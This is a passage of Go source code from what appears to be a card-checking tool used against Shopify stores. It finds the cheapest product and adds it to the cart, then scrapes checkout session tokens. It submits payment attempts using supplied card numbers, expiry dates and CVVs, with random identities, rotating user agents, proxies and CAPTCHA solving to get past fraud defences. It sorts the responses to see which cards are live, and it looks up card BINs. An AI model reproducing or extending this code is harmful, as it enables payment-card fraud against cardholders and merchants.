			if rs, ok := vm["requires_shipping"].(bool); ok {
				ships = rs
			}
			if physicalOnly && !ships {
				continue
			}
			// .js endpoint returns price in cents (e.g. 2900 -> 29.00)
			var cents float64
			switch pv := vm["price"].(type) {
			case float64:
				cents = pv
			case string:
				cents, _ = strconv.ParseFloat(strings.ReplaceAll(pv, ",", ""), 64)
			}
			price := cents / 100.0
			if price <= 0 {
				continue
			}
			vidStr := ""
			switch vid := vm["id"].(type) {
			case float64:
				vidStr = strconv.FormatInt(int64(vid), 10)
			case json.Number:
				vidStr = vid.String()
			default:
				vidStr = fmt.Sprintf("%v", vid)
			}
			if vidStr != "" && vidStr != "<nil>" && (bestPriceJS < 0 || price < bestPriceJS) {
				bestPriceJS = price
				bestFromJS = &ProductResult{
					Site:             base,
					Price:            fmt.Sprintf("%.2f", price),
					Currency:         curr,
					VariantID:        vidStr,
					RequiresShipping: ships,
				}
			}
		}
		if bestFromJS != nil {
			return bestFromJS
		}
	}

	return nil
}

func fetchProductsWithMode(domain, proxyStr string, physicalOnly bool) (*ProductResult, error) {
	if !strings.HasPrefix(domain, "http") {
		domain = "https://" + domain
	}
	base := strings.TrimRight(domain, "/")
	cacheKey := base
	if physicalOnly {
		cacheKey = base + "|phys"
	}

	if v, ok := productCache.Load(cacheKey); ok {
		entry := v.(cachedProductEntry)
		if time.Now().Before(entry.expiresAt) && entry.res != nil {
			cp := *entry.res
			return &cp, nil
		}
	}

	defaultCurr := detectCurrencyByDomain(base)

	// Direct client first for storefront product discovery (avoids proxy 403/WAF blocks on catalog endpoints)
	if directClient, err := newTLSClient(""); err == nil {
		if res := fetchProductsViaFallbacks(directClient, base, defaultCurr, physicalOnly); res != nil {
			productCache.Store(cacheKey, cachedProductEntry{res: res, expiresAt: time.Now().Add(30 * time.Minute)})
			return res, nil
		}
	}

	// Fallback through user proxy if direct IP is geo-blocked
	proxyURL := buildProxyURL(proxyStr)
	if proxyURL != "" {
		if pxClient, err := newTLSClient(proxyURL); err == nil {
			if res := fetchProductsViaFallbacks(pxClient, base, defaultCurr, physicalOnly); res != nil {
				productCache.Store(cacheKey, cachedProductEntry{res: res, expiresAt: time.Now().Add(30 * time.Minute)})
				return res, nil
			}
		}
	}

	return nil, fmt.Errorf("no valid products with price > 0")
}

func fetchProducts(domain, proxyStr string) (*ProductResult, error) {
	return fetchProductsWithMode(domain, proxyStr, false)
}

func fetchProductsPhysical(domain, proxyStr string) (*ProductResult, error) {
	return fetchProductsWithMode(domain, proxyStr, true)
}

// BIN lookup

type BINInfo struct {
	Brand   string
	Type    string
	Level   string
	Bank    string
	Country string
	Flag    string
}

var binFallback = BINInfo{"-", "-", "-", "-", "-", "🏳️"}

func binLookup(bin string) BINInfo {
	bin = strings.TrimSpace(bin)
	if len(bin) > 6 {
		bin = bin[:6]
	}
	if len(bin) < 6 {
		return binFallback
	}
	if v, ok := binCache.Load(bin); ok {
		return v.(BINInfo)
	}

	type attempt struct {
		url   string
		parse func([]byte) (BINInfo, bool)
	}
	attempts := []attempt{
		{
			"https://bins.antipublic.cc/bins/" + bin,
			func(b []byte) (BINInfo, bool) {
				var d map[string]interface{}
				if json.Unmarshal(b, &d) != nil {
					return binFallback, false
				}
				brand := fmt.Sprintf("%v", d["brand"])
				if brand == "" || brand == "<nil>" {
					return binFallback, false
				}
				return BINInfo{
					Brand: orDash(brand), Type: orDash(fmt.Sprintf("%v", d["type"])),
					Level: orDash(fmt.Sprintf("%v", d["level"])), Bank: orDash(fmt.Sprintf("%v", d["bank"])),
					Country: orDash(fmt.Sprintf("%v", d["country_name"])), Flag: orDash(fmt.Sprintf("%v", d["country_flag"])),
				}, true
			},
		},
		{
			"https://lookup.binlist.net/" + bin,
			func(b []byte) (BINInfo, bool) {
				var d map[string]interface{}
				if json.Unmarshal(b, &d) != nil {
					return binFallback, false
				}
				scheme := strings.ToUpper(fmt.Sprintf("%v", d["scheme"]))
				if scheme == "" || scheme == "<NIL>" {
					return binFallback, false
				}
				bankName := ""
				if bk, ok := d["bank"].(map[string]interface{}); ok {
					bankName = fmt.Sprintf("%v", bk["name"])
				}
				countryName, countryEmoji := "", "🏳️"
				if co, ok := d["country"].(map[string]interface{}); ok {
					countryName = fmt.Sprintf("%v", co["name"])
					if em := fmt.Sprintf("%v", co["emoji"]); em != "" && em != "<nil>" {
						countryEmoji = em
					}
				}
				return BINInfo{
					Brand: scheme, Type: strings.ToUpper(fmt.Sprintf("%v", d["type"])),
					Level: orDash(fmt.Sprintf("%v", d["brand"])), Bank: orDash(bankName),
					Country: orDash(countryName), Flag: countryEmoji,
				}, true
			},
		},
	}

	stdClient := &http.Client{
		Timeout: 8 * time.Second,
		Transport: &http.Transport{
			TLSHandshakeTimeout:   5 * time.Second,
			ResponseHeaderTimeout: 7 * time.Second,
			TLSClientConfig:       &tls.Config{InsecureSkipVerify: true},
			DialContext: (&net.Dialer{
				Timeout:   5 * time.Second,
				KeepAlive: 30 * time.Second,
			}).DialContext,
			MaxIdleConns:        100,
			MaxIdleConnsPerHost: 20,
			MaxConnsPerHost:     0,
			IdleConnTimeout:     60 * time.Second,
		},
	}
	type result struct {
		info BINInfo
		ok   bool
	}
	ch := make(chan result, len(attempts))
	for _, a := range attempts {
		a := a
		go func() {
			resp, err := stdClient.Get(a.url)
			if err != nil {
				ch <- result{binFallback, false}
				return
			}
			defer resp.Body.Close()
			if resp.StatusCode != 200 {
				ch <- result{binFallback, false}
				return
			}
			b, _ := io.ReadAll(resp.Body)
			info, ok := a.parse(b)
			ch <- result{info, ok}
		}()
	}
	for range attempts {
		r := <-ch
		if r.ok {
			binCache.Store(bin, r.info)
			return r.info
		}
	}
	return binFallback
}

func orDash(s string) string {
	if s == "" || s == "<nil>" || s == "<NIL>" {
		return "-"
	}
	return s
}

type CheckResult struct {
	Success  bool
	Response string
	Gateway  string
	Price    string
	Currency string
}

func generatePageID() string {
	b := make([]byte, 8)
	rand.Read(b)
	return fmt.Sprintf("%016x", b)
}

func evalRetrySubmit(sr map[string]interface{}, client tlsclient.HttpClient, gqlURL string, gqlHeaders map[string]string, sst, gateway, totalPrice, currency string) CheckResult {
	if sr == nil {
		return CheckResult{false, "nil retry result", gateway, totalPrice, currency}
	}
	typeName := fmt.Sprintf("%v", sr["__typename"])
	switch typeName {
	case "SubmitSuccess", "SubmitAlreadyAccepted", "SubmittedForCompletion", "SubmitSuccessWithReceipt":
		rc := navMap(sr, "receipt")
		if rc == nil || len(rc) == 0 {
			return CheckResult{false, "Submit accepted but no receipt", gateway, totalPrice, currency}
		}
		rcType := fmt.Sprintf("%v", rc["__typename"])
		if rcType == "ProcessedReceipt" {
			if po := navMap(rc, "purchaseOrder"); po != nil {
				if tp := navMap(po, "totalAmountToPay"); tp != nil {
					if a := formatPositivePrice(fmt.Sprintf("%v", tp["amount"])); a != "" {
						totalPrice = a
					}
					if c := fmt.Sprintf("%v", tp["currencyCode"]); c != "" && c != "<nil>" {
						currency = c
					}
				}
			}
			return CheckResult{true, "ORDER_PLACED", gateway, totalPrice, currency}
		}
		rid := fmt.Sprintf("%v", rc["id"])
		if rid == "" || rid == "<nil>" {
			return CheckResult{false, "Submit accepted no receipt ID", gateway, totalPrice, currency}
		}
		pollBody := map[string]interface{}{
			"id":            opIDPollForReceipt,
			"variables":     map[string]interface{}{"receiptId": rid, "sessionToken": sst},
			"operationName": "PollForReceipt",
		}
		time.Sleep(1 * time.Second)
		for poll := 0; poll < 4; poll++ {
			_, pt, _ := doGQLRequest(client, gqlURL, map[string]string{"operationName": "PollForReceipt"}, gqlHeaders, pollBody)
			if isCaptchaRequired(pt) {
				return CheckResult{true, "CARD_DECLINED", gateway, totalPrice, currency}
			}
			var pj map[string]interface{}
			if json.Unmarshal([]byte(pt), &pj) != nil {
				time.Sleep(1 * time.Second)
				continue
			}
			prec := navMap(pj, "data", "receipt")
			if prec == nil {
				time.Sleep(1 * time.Second)
				continue
			}
			ptn := fmt.Sprintf("%v", prec["__typename"])
			switch ptn {
			case "ProcessedReceipt":
				if po := navMap(prec, "purchaseOrder"); po != nil {
					if tp := navMap(po, "totalAmountToPay"); tp != nil {
						if a := formatPositivePrice(fmt.Sprintf("%v", tp["amount"])); a != "" {
							totalPrice = a
						}
						if c := fmt.Sprintf("%v", tp["currencyCode"]); c != "" && c != "<nil>" {
							currency = c
						}
					}
				}
				return CheckResult{true, "ORDER_PLACED", gateway, totalPrice, currency}
			case "FailedReceipt":
				if pe := navMap(prec, "processingError"); pe != nil {
					pet := fmt.Sprintf("%v", pe["__typename"])
					if pet == "PaymentFailed" {
						code := fmt.Sprintf("%v", pe["code"])
						msg := fmt.Sprintf("%v", pe["messageUntranslated"])
						if (code == "GENERIC_ERROR" || code == "PAYMENT_FAILED" || code == "<nil>" || code == "") && msg != "" && msg != "<nil>" {
							return CheckResult{true, sanitizeMsg(extractCleanResponse(msg)), gateway, totalPrice, currency}
						}
						if code != "" && code != "<nil>" {
							return CheckResult{true, sanitizeMsg(extractCleanResponse(code)), gateway, totalPrice, currency}
						}
					}
					code := fmt.Sprintf("%v", pe["code"])
					if code != "" && code != "<nil>" {
						return CheckResult{true, sanitizeMsg(extractCleanResponse(code)), gateway, totalPrice, currency}
					}
				}
				return CheckResult{true, "CARD_DECLINED", gateway, totalPrice, currency}
			case "ActionRequiredReceipt":
				return CheckResult{true, "OTP_REQUIRED", gateway, totalPrice, currency}
			case "ProcessingReceipt", "WaitingReceipt":
				time.Sleep(1 * time.Second)
				continue
			}
		}
		return CheckResult{true, "MISMATCHED_BILL", gateway, totalPrice, currency}
	case "SubmitFailed":
		return CheckResult{false, extractCleanResponse(fmt.Sprintf("%v", sr["reason"])), gateway, totalPrice, currency}
	case "SubmitRejected":
		errs := navSlice(sr, "errors")
		if len(errs) > 0 {
			if em, ok := errs[0].(map[string]interface{}); ok {
				code := fmt.Sprintf("%v", em["code"])
				lm := fmt.Sprintf("%v", em["localizedMessage"])
				if code != "" && code != "<nil>" {
					return CheckResult{false, sanitizeMsg(extractCleanResponse(code)), gateway, totalPrice, currency}
				}
				return CheckResult{false, sanitizeMsg(extractCleanResponse(lm)), gateway, totalPrice, currency}
			}
		}
		return CheckResult{false, "SubmitRejected on retry", gateway, totalPrice, currency}
	}
	return CheckResult{false, "Unexpected retry result: " + typeName, gateway, totalPrice, currency}
}

func processCard(cc, mes, ano, cvv, siteURL, proxyStr string) CheckResult {
	return processCardFull(cc, mes, ano, cvv, siteURL, nil, proxyStr, false)
}

func processCardFull(cc, mes, ano, cvv, siteURL string, prodOverride *ProductResult, proxyStr string, triedDigital bool) CheckResult {
	gateway := "Shopify Payments"
	ourl := siteURL
	if !strings.HasPrefix(ourl, "http") {
		ourl = "https://" + ourl
	}

	currency := detectCurrencyByDomain(ourl)
	totalPrice := "0.00"

	ua := pickUAProfile()
	acceptLang := acceptLangs[rand.Intn(len(acceptLangs))]
	addr := pickAddr(ourl)
	firstName, lastName := randomName()
	email := generateEmail(firstName, lastName)

	proxyURL := buildProxyURL(proxyStr)
	client, err := newTLSClient(proxyURL)
	if err != nil && proxyURL != "" {
		client, err = newTLSClient("")
	}
	if err != nil {
		return CheckResult{false, "TLS client error: " + err.Error(), gateway, totalPrice, currency}
	}
	deliveryRetried := false

	var prod *ProductResult
	if prodOverride != nil {
		prod = prodOverride
	} else {
		var fetchErr error
		prod, fetchErr = fetchProducts(ourl, proxyStr)
		if fetchErr != nil {
			return CheckResult{false, fetchErr.Error(), gateway, totalPrice, currency}
		}
	}

	// Set initial price & currency immediately from discovered product so it never defaults to "?"
	if p := formatPositivePrice(prod.Price); p != "" {
		totalPrice = p
	}
	if prod.Currency != "" {
		currency = prod.Currency
	}

	variantID := prod.VariantID
	requiresShipping := prod.RequiresShipping

	doCartAdd := func(c tlsclient.HttpClient, vid string) (bool, int, error) {
		cartURL2 := ourl + "/cart/add.js"

		setCartHeaders := func(req *fhttp.Request, ct string) {
			req.Header = fhttp.Header{
				"user-agent":       []string{ua.UA},
				"accept":           []string{"application/json, text/javascript, */*; q=0.01"},
				"accept-language":  []string{acceptLang},
				"content-type":     []string{ct},
				"origin":           []string{ourl},
				"referer":          []string{ourl + "/"},
				"x-requested-with": []string{"XMLHttpRequest"},
				"sec-fetch-dest":   []string{"empty"},
				"sec-fetch-mode":   []string{"cors"},
				"sec-fetch-site":   []string{"same-origin"},
				fhttp.HeaderOrderKey: []string{
					"user-agent", "accept", "accept-language", "content-type",
					"origin", "referer", "x-requested-with",
					"sec-ch-ua", "sec-ch-ua-mobile", "sec-ch-ua-platform",
					"sec-fetch-dest", "sec-fetch-mode", "sec-fetch-site",
				},
			}
			if ua.ChUA != "" {
				req.Header.Set("sec-ch-ua", ua.ChUA)
				req.Header.Set("sec-ch-ua-mobile", ua.ChMobile)
				req.Header.Set("sec-ch-ua-platform", ua.ChPlatform)
			}
		}

		tryOnce := func(vid2 string) (bool, int, error) {
			cr, _ := fhttp.NewRequest("POST", cartURL2, strings.NewReader(fmt.Sprintf("id=%s&quantity=1", vid2)))
			setCartHeaders(cr, "application/x-www-form-urlencoded")
			cResp, cErr := c.Do(cr)
			cStatus := 0
			if cResp != nil {
				cStatus = cResp.StatusCode
				io.Copy(io.Discard, cResp.Body)
				cResp.Body.Close()
			}
			if cErr == nil && cStatus == 200 {
				return true, cStatus, nil
			}
			if cStatus == 429 || cStatus == 503 {
				time.Sleep(time.Duration(600+rand.Intn(800)) * time.Millisecond)
				cr3, _ := fhttp.NewRequest("POST", cartURL2, strings.NewReader(fmt.Sprintf("id=%s&quantity=1", vid2)))
				setCartHeaders(cr3, "application/x-www-form-urlencoded")
				r3, e3 := c.Do(cr3)
				if r3 != nil {
					cStatus = r3.StatusCode
					io.Copy(io.Discard, r3.Body)
					r3.Body.Close()
				}
				if e3 == nil && cStatus == 200 {
					return true, cStatus, nil
				}
				return false, cStatus, fmt.Errorf("rate limited (HTTP %d)", cStatus)
			}
			varIDInt := 0
			fmt.Sscanf(vid2, "%d", &varIDInt)
			jsonCD, _ := json.Marshal(map[string]interface{}{
				"items": []interface{}{map[string]interface{}{"id": varIDInt, "quantity": 1}},
			})
			cr2, _ := fhttp.NewRequest("POST", cartURL2, bytes.NewReader(jsonCD))
			setCartHeaders(cr2, "application/json")
			cResp2, cErr2 := c.Do(cr2)
			if cResp2 != nil {
				cStatus = cResp2.StatusCode
				io.Copy(io.Discard, cResp2.Body)
				cResp2.Body.Close()
			}
			return cErr2 == nil && cStatus == 200, cStatus, cErr2
		}

		time.Sleep(time.Duration(rand.Intn(350)+50) * time.Millisecond)
		ok, st, err := tryOnce(vid)
		if !ok && st == 422 {
			time.Sleep(time.Duration(rand.Intn(600)+400) * time.Millisecond)
			if clientNP2, npErr := newTLSClient(""); npErr == nil {
				cOld := c
				c = clientNP2
				ok2, st2, err2 := tryOnce(vid)
				if ok2 {
					client = clientNP2
					return ok2, st2, err2
				}
				c = cOld
				freshProd, ferr := fetchProducts(ourl, "")
				if ferr == nil && freshProd != nil && freshProd.VariantID != "" && freshProd.VariantID != vid {
					c = clientNP2
					ok3, st3, err3 := tryOnce(freshProd.VariantID)
					if ok3 {
						variantID = freshProd.VariantID
						requiresShipping = freshProd.RequiresShipping
						if fp := formatPositivePrice(freshProd.Price); fp != "" {
							totalPrice = fp
						}
						client = clientNP2
					}
					return ok3, st3, err3
				}
				_ = st2
				_ = err2
			}
		}
		return ok, st, err
	}

	cartOK, cartStatus, cartErr := doCartAdd(client, variantID)
	if !cartOK && proxyURL != "" {
		clientNP, npErr := newTLSClient("")
		if npErr == nil {
			cartOK, cartStatus, cartErr = doCartAdd(clientNP, variantID)
			if cartOK {
				client = clientNP
			}
		}
	}
	if !cartOK {
		errMsg := "Cart add failed"
		if cartErr != nil {
			errMsg = "Cart add error: " + cartErr.Error()
		} else if cartStatus > 0 {
			errMsg = fmt.Sprintf("Cart add HTTP %d", cartStatus)
		}
		return CheckResult{false, errMsg, gateway, totalPrice, currency}
	}

	checkoutEndpoint := ourl + "/checkout/"
	chkReq, _ := fhttp.NewRequest("POST", checkoutEndpoint, nil)
	chkReq.Header = fhttp.Header{
		"user-agent":                []string{ua.UA},
		"accept":                    []string{"text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7"},
		"accept-language":           []string{acceptLang},
		"cache-control":             []string{"max-age=0"},
		"content-type":              []string{"application/x-www-form-urlencoded"},
		"origin":                    []string{ourl},
		"referer":                   []string{ourl + "/cart"},
		"upgrade-insecure-requests": []string{"1"},
		"sec-fetch-dest":            []string{"document"},
		"sec-fetch-mode":            []string{"navigate"},
		"sec-fetch-site":            []string{"same-origin"},
		"sec-fetch-user":            []string{"?1"},
		fhttp.HeaderOrderKey: []string{
			"user-agent", "accept", "accept-language", "cache-control",
			"content-type", "origin", "referer", "upgrade-insecure-requests",
			"sec-ch-ua", "sec-ch-ua-mobile", "sec-ch-ua-platform",
			"sec-fetch-dest", "sec-fetch-mode", "sec-fetch-site", "sec-fetch-user",
		},
	}
	if ua.ChUA != "" {
		chkReq.Header.Set("sec-ch-ua", ua.ChUA)
		chkReq.Header.Set("sec-ch-ua-mobile", ua.ChMobile)
		chkReq.Header.Set("sec-ch-ua-platform", ua.ChPlatform)
	}
	checkoutResp, err := client.Do(chkReq)
	if err != nil {
		if proxyURL != "" {
			clientNPco, npcoErr := newTLSClient("")
			if npcoErr == nil {
				chkReq2, _ := fhttp.NewRequest("POST", checkoutEndpoint, nil)
				chkReq2.Header = chkReq.Header
				if co2, err2 := clientNPco.Do(chkReq2); err2 == nil {
					checkoutResp = co2
					client = clientNPco
					err = nil
				}
			}
		}
		if err != nil {
			return CheckResult{false, "Checkout error: " + err.Error(), gateway, totalPrice, currency}
		}
	}
	defer checkoutResp.Body.Close()
	checkoutBody, _ := io.ReadAll(checkoutResp.Body)
	text := string(checkoutBody)

	checkoutFinalURL := checkoutEndpoint
	if checkoutResp.Request != nil && checkoutResp.Request.URL != nil {
		checkoutFinalURL = checkoutResp.Request.URL.String()
	}

	if strings.Contains(strings.ToLower(checkoutFinalURL), "login") {
		return CheckResult{false, "Site requires login!", gateway, totalPrice, currency}
	}
	if strings.Contains(strings.ToLower(text), "we couldn't complete your") ||
		strings.Contains(strings.ToLower(text), "we couldn't complete") ||
		strings.Contains(strings.ToLower(text), "we could not complete") {
		return CheckResult{false, "Checkout: We couldn't complete", gateway, totalPrice, currency}
	}

	sst := checkoutResp.Header.Get("X-Checkout-One-Session-Token")
	if sst == "" {
		sst = checkoutResp.Header.Get("x-checkout-one-session-token")
	}
	if sst == "" {
		sst = extractBetween(text, `name="serialized-sessionToken" content="&quot;`, `&quot;`)
	}
	if sst == "" {
		sst = extractBetween(text, `name="serialized-sessionToken" content="`, `"`)
	}
	if sst == "" {
		sst = extractBetween(text, `"serializedSessionToken":"`, `"`)
	}
	if sst == "" {
		sst = extractBetween(text, `data-session-token="`, `"`)
	}
	if sst == "" {
		sst = extractBetween(text, `"sessionToken":"`, `"`)
	}
	if sst == "" {
		sst = extractBetween(text, "sessionToken&quot;:&quot;", "&quot;")
	}
	if sst == "" {
		sst = extractBetween(text, `"token":"`, `"`)
	}
	if sst == "" {
		sst = extractBetween(text, `"checkoutToken":"`, `"`)
	}
	if sst == "" {
		if u, uerr := url.Parse(checkoutFinalURL); uerr == nil {
			if t := u.Query().Get("token"); t != "" {
				sst = t
			}
		}
	}

	attemptToken := ""
	if m := regexp.MustCompile(`/checkouts/cn/([^/?]+)`).FindStringSubmatch(checkoutFinalURL); len(m) > 1 {
		attemptToken = m[1]
	}
	if attemptToken == "" {
		parts := strings.Split(strings.Split(checkoutFinalURL, "?")[0], "/")
		if len(parts) > 0 {
			attemptToken = parts[len(parts)-1]
		}
	}

	queueToken := extractBetween(text, `"queueToken":"`, `"`)
	if queueToken == "" {
		queueToken = extractBetween(text, "queueToken&quot;:&quot;", "&quot;")
	}
	stableID := extractBetween(text, `"stableId":"`, `"`)
	if stableID == "" {
		stableID = extractBetween(text, "stableId&quot;:&quot;", "&quot;")
	}
	if stableID == "" {
		stableID = "1"
	}

	merch := extractBetween(text, "ProductVariantMerchandise/", "&quot;")
	if merch == "" {
		merch = extractBetween(text, "ProductVariantMerchandise/", `&q`)
	}
	if merch == "" {
		merch = extractBetween(text, `"merchandiseId":"gid://shopify/ProductVariantMerchandise/`, `"`)
	}
	if merch == "" {
		merch = variantID
	}

	if c := extractBetween(text, "currencyCode&quot;:&quot;", "&quot;"); c != "" {
		currency = c
	} else if c := extractBetween(text, `"currencyCode":"`, `"`); c != "" {
		currency = c
	}

	if cc2, ok := currencyToCountry[strings.ToUpper(currency)]; ok {
		addr = pickAddrByCountry(cc2)
	}

	subtotal := extractBetween(text, `"subtotalBeforeTaxesAndShipping":{"value":{"amount":"`, `"`)
	if subtotal == "" {
		subtotal = extractBetween(text, "subtotalBeforeTaxesAndShipping&quot;:{&quot;value&quot;:{&quot;amount&quot;:&quot;", "&quot;")
	}
	if pSub := formatPositivePrice(subtotal); pSub != "" {
		totalPrice = pSub
	} else if pProd := formatPositivePrice(prod.Price); pProd != "" {
		totalPrice = pProd
	}

	unescaped := strings.NewReplacer("&quot;", `"`, "&amp;", "&", "&#39;", "'").Replace(text)
	buildID := ""
	if m := regexp.MustCompile(`"commitSha"\s*:\s*"([a-f0-9]{40})"`).FindStringSubmatch(unescaped); len(m) > 1 {
		buildID = m[1]
	}
	sourceToken := extractBetween(text, `name="serialized-sourceToken" content="`, `"`)
	identSig := extractBetween(text, "checkoutCardsinkCallerIdentificationSignature&quot;:&quot;", "&quot;")
	if identSig == "" {
		identSig = extractBetween(unescaped, `CardsinkCallerIdentificationSignature":"`, `"`)
	}
	if identSig == "" {
		identSig = extractBetween(unescaped, `checkoutCardsinkCallerIdentificationSignature":"`, `"`)
	}
	if identSig == "" {
		if m := regexp.MustCompile(`[Cc]ardsink[Cc]aller[Ii]dentification[Ss]ignature[":\s]+([A-Za-z0-9+/=_\-.]+)`).FindStringSubmatch(unescaped); len(m) > 1 {
			identSig = m[1]
		}
	}

	vaultURL := ""
	if m := regexp.MustCompile(`(https://[a-z0-9._-]*(?:shopifycs|shopifyinc)\.[a-z.]+/sessions)`).FindStringSubmatch(unescaped); len(m) > 1 {
		vaultURL = m[1]
	}
	if vaultURL == "" {
		if m := regexp.MustCompile(`"hostedFields[Uu]rl"\s*:\s*"(https://[^/"]+[^"]*?)"`).FindStringSubmatch(unescaped); len(m) > 1 {
			if pu, perr := url.Parse(m[1]); perr == nil {
				vaultURL = pu.Scheme + "://" + pu.Host + "/sessions"
			}
		}
	}

	vaultDomain := ""
	if m := regexp.MustCompile(`"hostedFields[Uu]rl"\s*:\s*"[^"]+"\s*,\s*"domain"\s*:\s*"([^"]+)"`).FindStringSubmatch(unescaped); len(m) > 1 {
		vaultDomain = m[1]
	}
	if vaultDomain == "" {
		if m := regexp.MustCompile(`shopify(?:inc|cs)[^"]*"[^"]*"domain"\s*:\s*"([^"]+)"`).FindStringSubmatch(unescaped); len(m) > 1 {
			vaultDomain = m[1]
		}
	}

	if sst == "" {
		return CheckResult{false, "Failed to get session token", gateway, totalPrice, currency}
	}

	gqlHeaders := map[string]string{
		"user-agent":                   ua.UA,
		"accept":                       "application/json, text/plain, */*",
		"accept-language":              acceptLang,
		"content-type":                 "application/json",
		"origin":                       ourl,
		"referer":                      ourl,
		"shopify-checkout-client":      "checkout-web/1.0",
		"shopify-checkout-source":      fmt.Sprintf(`id="%s", type="cn"`, attemptToken),
		"x-checkout-one-session-token": sst,
		"sec-fetch-dest":               "empty",
		"sec-fetch-mode":               "cors",
		"sec-fetch-site":               "same-origin",
	}
	if ua.ChUA != "" {
		gqlHeaders["sec-ch-ua"] = ua.ChUA
		gqlHeaders["sec-ch-ua-mobile"] = ua.ChMobile
		gqlHeaders["sec-ch-ua-platform"] = ua.ChPlatform
	}
	if buildID != "" {
		gqlHeaders["x-checkout-web-build-id"] = buildID
		gqlHeaders["x-checkout-web-deploy-stage"] = "production"
		gqlHeaders["x-checkout-web-server-handling"] = "fast"
		gqlHeaders["x-checkout-web-server-rendering"] = "yes"
	}
	if sourceToken != "" {
		gqlHeaders["x-checkout-web-source-id"] = sourceToken
	}

	gqlURL := fmt.Sprintf("https://%s/checkouts/internal/graphql/persisted", parseHostname(ourl))

	buildDeliveryLines := func(shipping bool) interface{} {
		if !shipping {
			return []interface{}{}
		}
		return []interface{}{map[string]interface{}{
			"destination": map[string]interface{}{
				"partialStreetAddress": map[string]interface{}{
					"address1": addr.Address1, "address2": "", "city": addr.City,
					"countryCode": addr.CountryCode, "postalCode": addr.PostalCode,
					"firstName": firstName, "lastName": lastName,
					"zoneCode": addr.ZoneCode, "phone": addr.Phone,
				},
			},
			"selectedDeliveryStrategy": map[string]interface{}{
				"deliveryStrategyMatchingConditions": map[string]interface{}{
					"estimatedTimeInTransit": map[string]interface{}{"any": true},
					"shipments":              map[string]interface{}{"any": true},
				},
				"options": map[string]interface{}{},
			},
			"targetMerchandiseLines": map[string]interface{}{"any": true},
			"deliveryMethodTypes":    []string{"SHIPPING"},
			"expectedTotalPrice":     map[string]interface{}{"any": true},
			"destinationChanged":     true,
		}}
	}

	noDeliveryReq := []interface{}{}
	if !requiresShipping {
		noDeliveryReq = []interface{}{map[string]interface{}{"stableId": stableID}}
	}

	merchandiseLines := []interface{}{map[string]interface{}{
		"stableId": stableID,
		"merchandise": map[string]interface{}{
			"productVariantReference": map[string]interface{}{
				"id":                fmt.Sprintf("gid://shopify/ProductVariantMerchandise/%s", merch),
				"variantId":         fmt.Sprintf("gid://shopify/ProductVariant/%s", variantID),
				"properties":        []interface{}{},
				"sellingPlanId":     nil,
				"sellingPlanDigest": nil,
			},
		},
		"quantity":             map[string]interface{}{"items": map[string]interface{}{"value": 1}},
		"expectedTotalPrice":   map[string]interface{}{"any": true},
		"lineComponentsSource": nil,
		"lineComponents":       []interface{}{},
	}}

	proposalVars := map[string]interface{}{
		"sessionInput": map[string]interface{}{"sessionToken": sst},
		"queueToken":   queueToken,
		"discounts":    map[string]interface{}{"lines": []interface{}{}, "acceptUnexpectedDiscounts": true},
		"delivery": map[string]interface{}{
			"deliveryLines":                 buildDeliveryLines(requiresShipping),
			"noDeliveryRequired":            noDeliveryReq,
			"useProgressiveRates":           false,
			"prefetchShippingRatesStrategy": nil,
			"supportsSplitShipping":         true,
		},
		"deliveryExpectations": map[string]interface{}{"deliveryExpectationLines": []interface{}{}},
		"merchandise":          map[string]interface{}{"merchandiseLines": merchandiseLines},
		"memberships":          map[string]interface{}{"memberships": []interface{}{}},
		"poNumber":             nil,
		"payment": map[string]interface{}{
			"totalAmount":  map[string]interface{}{"any": true},
			"paymentLines": []interface{}{},
			"billingAddress": map[string]interface{}{"streetAddress": map[string]interface{}{
				"address1": "", "city": "", "countryCode": addr.CountryCode,
				"lastName": "", "zoneCode": addr.ZoneCode, "phone": "",
			}},
		},
		"buyerIdentity": map[string]interface{}{
			"customer":          map[string]interface{}{"presentmentCurrency": currency, "countryCode": addr.CountryCode},
			"email":             email, "emailChanged": false,
			"phoneCountryCode":  addr.CountryCode,
			"marketingConsent":  []interface{}{map[string]interface{}{"email": map[string]interface{}{"value": email}}},
			"shopPayOptInPhone": map[string]interface{}{"countryCode": addr.CountryCode},
			"rememberMe":        false,
		},
		"tip": map[string]interface{}{"tipLines": []interface{}{}},
		"taxes": map[string]interface{}{
			"proposedAllocations":           nil,
			"proposedTotalAmount":           map[string]interface{}{"value": map[string]interface{}{"amount": "0", "currencyCode": currency}},
			"proposedTotalIncludedAmount":   nil,
			"proposedMixedStateTotalAmount": nil,
			"proposedExemptions":            []interface{}{},
		},
		"note":                  map[string]interface{}{"message": nil, "customAttributes": []interface{}{}},
		"localizationExtension": map[string]interface{}{"fields": []interface{}{}},
		"nonNegotiableTerms":    nil,
		"scriptFingerprint": map[string]interface{}{
			"signature": nil, "signatureUuid": nil,
			"lineItemScriptChanges": []interface{}{}, "paymentScriptChanges": []interface{}{},
			"shippingScriptChanges": []interface{}{},
		},
		"optionalDuties":           map[string]interface{}{"buyerRefusesDuties": false},
		"transformerFingerprintV2": nil,
	}

	proposalBody := map[string]interface{}{
		"id":            opIDProposal,
		"variables":     proposalVars,
		"operationName": "Proposal",
	}

	var respText string
	for i := 0; i < 2; i++ {
		_, respText, err = doGQLRequest(client, gqlURL, map[string]string{"operationName": "Proposal"}, gqlHeaders, proposalBody)
		if err != nil {
			if i == 1 {
				return CheckResult{false, "Proposal request failed: " + err.Error(), gateway, totalPrice, currency}
			}
			time.Sleep(time.Second)
			continue
		}
		trimmed := strings.TrimSpace(respText)
		if trimmed != "" && !strings.HasPrefix(strings.ToLower(trimmed[:min(15, len(trimmed))]), "<") {
			break
		}
		if i == 0 {
			time.Sleep(time.Second)
		}
	}

	if isCaptchaRequired(respText) {
		if solved, _ := resolveCaptchaIfPresent(context.Background(), globalCaptchaCfg, respText, checkoutFinalURL, ua.UA, proxyURL, gqlHeaders, proposalVars); solved {
			_, respText, _ = doGQLRequest(client, gqlURL, map[string]string{"operationName": "Proposal"}, gqlHeaders, proposalBody)
		}
		if isCaptchaRequired(respText) {
			recordCaptchaSite(ourl)
			return CheckResult{false, "CAPTCHA_REQUIRED", gateway, totalPrice, currency}
		}
	}
	if respText == "" {
		return CheckResult{false, "Empty response (Proposal shipping)", gateway, totalPrice, currency}
	}

	var propResp map[string]interface{}
	if err := json.Unmarshal([]byte(respText), &propResp); err != nil {
		return CheckResult{false, "Invalid JSON from Proposal: " + err.Error(), gateway, totalPrice, currency}
	}
	if errs, ok := propResp["errors"]; ok {
		errList, _ := errs.([]interface{})
		msgs := make([]string, 0)
		for _, e := range errList {
